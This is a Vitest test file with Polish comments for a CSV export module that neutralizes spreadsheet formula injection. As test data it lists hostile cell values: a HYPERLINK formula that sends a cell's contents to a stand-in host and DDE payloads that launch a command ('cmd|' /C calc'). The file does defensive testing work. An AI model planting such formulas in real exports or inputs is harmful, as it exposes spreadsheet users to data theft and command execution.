import { describe, expect, it } from "vitest";
import { csvResponse, formatCell, neutralize, num, toCsv } from "@/lib/csv/export";

// Eksport odporny na formuły (wymaganie 9, Z-13): złośliwe teksty z importu (stacja), z rezerwacji (cel) i z konta
// Google (imię) nie mogą wykonać się w Excelu. Liczby formatujemy sami, więc ujemna zostaje liczbą.

describe("neutralize: komórki tekstowe", () => {
  const dangerous = [
    '=HYPERLINK("http://zly.example/?x="&A1;"Kliknij")',
    "@SUM(A1:A9)",
    "+48 600 000 000",
    "-2+3",
    "=cmd|' /C calc'!A0",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "  =1+1",
    " =1+1",
    "＝1+1",
    "＋1",
    "－1",
    "＠SUM(A1)",
  ];
  it.each(dangerous)("%j dostaje apostrof", (text) => {
    expect(neutralize(text)).toBe(`'${text}`);
  });

  it("zwykły tekst bez zmian", () => {
    for (const text of ["Orlen, Rzeszów", "Tomasz R.", "Klient w Tarnowie", "2026-11-07", "52 l", "a=b", "e-mail"]) {
      expect(neutralize(text)).toBe(text);
    }
  });
});

describe("formatCell", () => {
  it("formuła z cudzysłowem i średnikiem: apostrof, potem cudzysłowy CSV", () => {
    expect(formatCell('=HYPERLINK("http://x";"y")')).toBe(`"'=HYPERLINK(""http://x"";""y"")"`);
  });
  it("cel rezerwacji @SUM(...)", () => {
    expect(formatCell("@SUM(1+1)*cmd|' /C calc'!A0")).toBe("'@SUM(1+1)*cmd|' /C calc'!A0");
  });
  it("liczba ujemna, którą formatujemy sami: bez apostrofu, z przecinkiem", () => {
    expect(formatCell(num(-12.5))).toBe("-12,50");
    expect(formatCell(num(61.875, 1))).toBe("61,9");
    expect(formatCell(num(1305.4))).toBe("1305,40");
    expect(formatCell(num(Number.NaN))).toBe("");
  });
  it("ta sama liczba jako tekst z bazy jest neutralizowana", () => {
    expect(formatCell("-12,50")).toBe("'-12,50");
  });
  it("data w Europe/Warsaw, także po zmianie czasu", () => {
    expect(formatCell(new Date("2026-11-07T09:15:00Z"))).toBe("2026-11-07 10:15");
    expect(formatCell(new Date("2026-07-07T08:15:00Z"))).toBe("2026-07-07 10:15");
  });
  it("pusta komórka", () => {
    expect(formatCell(null)).toBe("");
    expect(formatCell(undefined)).toBe("");
  });
  it("tekst z nową linią i średnikiem w cudzysłowie", () => {
    expect(formatCell("a;b")).toBe('"a;b"');
    expect(formatCell("linia 1\nlinia 2")).toBe('"linia 1\nlinia 2"');
  });
});

describe("toCsv", () => {
  it("BOM, średnik, CRLF; nagłówek też neutralizowany", () => {
    const csv = toCsv(["Stacja", "=Litry"], [["Shell, Kraków", num(52)], ["=1+1", num(-1)]]);
    expect(csv).toBe("﻿Stacja;'=Litry\r\nShell, Kraków;52,00\r\n'=1+1;-1,00\r\n");
  });
});

describe("csvResponse", () => {
  it("nagłówki pobierania i bezpieczna nazwa pliku", async () => {
    const res = csvResponse('transakcje 2026-11";.csv', "x");
    expect(res.headers.get("Content-Type")).toBe("text/csv; charset=utf-8");
    expect(res.headers.get("Content-Disposition")).toBe('attachment; filename="transakcje_2026-11__.csv"');
    expect(res.headers.get("X-Content-Type-Options")).toBe("nosniff");
    expect(await res.text()).toBe("x");
  });
});
